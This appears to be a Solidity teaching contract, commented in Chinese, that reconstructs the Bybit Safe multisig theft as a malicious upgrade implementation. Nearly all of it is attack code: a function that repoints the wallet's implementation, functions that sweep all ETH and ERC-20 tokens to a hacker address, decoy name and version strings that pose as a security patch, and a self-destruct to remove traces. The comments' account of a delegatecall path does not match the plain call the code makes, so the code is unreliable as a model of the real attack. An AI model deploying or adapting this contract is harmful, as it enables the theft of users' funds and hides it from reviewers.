// SPDX-License-Identifier: MIT
pragma solidity ^0.8.20;

/**
 * @title MaliciousUpgrade
 * @notice 黑客部署的恶意合约 —— Bybit 被盗案核心
 *
 * 攻击链条：
 *   1. 黑客提前部署此合约到链上
 *   2. 通过篡改 Safe 前端 JS，将多签交易的 to/dada 替换为:
 *      - to = 本合约地址
 *      - data = attack() → 执行 upgradeTo(本合约) + drain()
 *   3. 多签通过后，Safe 合约的 implementation 被指向本合约
 *   4. 黑客获得 Safe 合约的完全控制权
 *   5. 调用 sweepETH() / sweepERC20() 转移所有资产
 *
 * 真实案例数据:
 *   - 被盗金额: ~15 亿美元 (ETH + stETH + 其他 ERC20)
 *   - 攻击时间: 2025年2月21日
 *   - 受影响: Bybit 冷钱包 (Safe 多签)
 *
 * ⚠️ 教育用途：本代码仅用于安全研究和教学演示
 */
contract MaliciousUpgrade {
    // ============ 状态变量 ============

    /// @notice 黑客控制地址 (接收被盗资产)
    address public immutable hacker;

    /// @notice 攻击是否已完成
    bool public drained;

    /// @notice 原 Safe 合约地址 (被攻击的目标)
    address public targetWallet;

    // ============ 事件 ============

    event WalletDrained(address indexed hacker, uint256 totalETH);
    event ERC20Swept(address indexed token, uint256 amount);
    event AttackComplete(string message);

    // ============ 构造函数 ============

    constructor(address _hacker) {
        require(_hacker != address(0), "Invalid hacker address");
        hacker = _hacker;
    }

    // ============ 修饰器 ============

    modifier onlyHacker() {
        require(msg.sender == hacker, "Only hacker");
        _;
    }

    // ============ 攻击入口 ============

    /**
     * @notice 主攻击函数
     * @param _wallet 目标 Safe 多签钱包地址
     *
     * 调用流程:
     *   1. SafeWallet.execTransaction() 通过 delegatecall 执行
     *   2. 内部调用 SafeWallet.upgradeTo(address(this))
     *   3. Safe 的 implementation 被指向本恶意合约
     *   4. 后续所有调用都会被路由到本合约
     */
    function attack(address _wallet) external {
        targetWallet = _wallet;

        // 步骤 1: 升级 Safe 合约实现为本恶意合约
        // 这通过 Safe 的 execTransactionFromModule → delegatecall 链执行
        (bool success, ) = _wallet.call(
            abi.encodeWithSignature("upgradeTo(address)", address(this))
        );
        require(success, "Upgrade failed");

        emit AttackComplete("Multisig upgraded to malicious contract");
    }

    // ============ 资产掠夺函数 ============

    /**
     * @notice 扫走所有 ETH
     *
     * 升级完成后，通过 Safe 合约的代理机制，所有调用都路由到本合约。
     * 黑客只需调用此函数即可转走全部 ETH。
     */
    function sweepETH() external onlyHacker {
        require(!drained, "Already drained");
        drained = true;

        uint256 balance = address(targetWallet).balance;
        require(balance > 0, "No ETH to sweep");

        // 通过 Safe 合约的 execTransactionFromModule 转走 ETH
        // 因为本合约现在是 implementation，所有调用都经过本合约
        (bool success, ) = targetWallet.call(
            abi.encodeWithSignature(
                "execTransactionFromModule(address,uint256,bytes)",
                hacker,
                balance,
                ""
            )
        );
        require(success, "ETH sweep failed");

        emit WalletDrained(hacker, balance);
    }

    /**
     * @notice 扫走所有 ERC20 代币
     * @param token ERC20 代币地址
     *
     * 真实案例中，Bybit 冷钱包持有多种资产:
     *   - ETH (~40万枚)
     *   - stETH (~9万枚)
     *   - 其他 ERC20 代币
     * 黑客通过此函数逐一转移
     */
    function sweepERC20(address token) external onlyHacker {
        // 获取代币余额
        (bool successBalance, bytes memory balanceData) = token.call(
            abi.encodeWithSignature("balanceOf(address)", targetWallet)
        );
        require(successBalance, "Balance check failed");

        uint256 balance = abi.decode(balanceData, (uint256));
        require(balance > 0, "No tokens to sweep");

        // 通过 Safe 合约转移代币
        (bool success, ) = targetWallet.call(
            abi.encodeWithSignature(
                "execTransactionFromModule(address,uint256,bytes)",
                token,
                0,
                abi.encodeWithSignature(
                    "transfer(address,uint256)",
                    hacker,
                    balance
                )
            )
        );
        require(success, "ERC20 sweep failed");

        emit ERC20Swept(token, balance);
    }

    // ============ 掩护函数 ============

    /**
     * @notice 伪装成正常的合约函数
     *
     * 这些函数的存在是为了让恶意合约在 Etherscan 上看起来
     * 像一个正常的升级合约，增加检测难度。
     */
    function name() external pure returns (string memory) {
        return "Safe Upgrade Implementation v2.1.0";
    }

    function version() external pure returns (string memory) {
        return "2.1.0-security-patch";
    }

    // ============ 自毁 (可选) ============

    /**
     * @notice 攻击完成后可选自毁，清除链上痕迹
     *
     * 注: Ethereum Dencun 升级后 SELFDESTRUCT 行为有变化，
     * 但此函数保留用于演示完整性。
     */
    function cleanup() external onlyHacker {
        require(drained, "Not drained yet");
        selfdestruct(payable(hacker));
    }
}
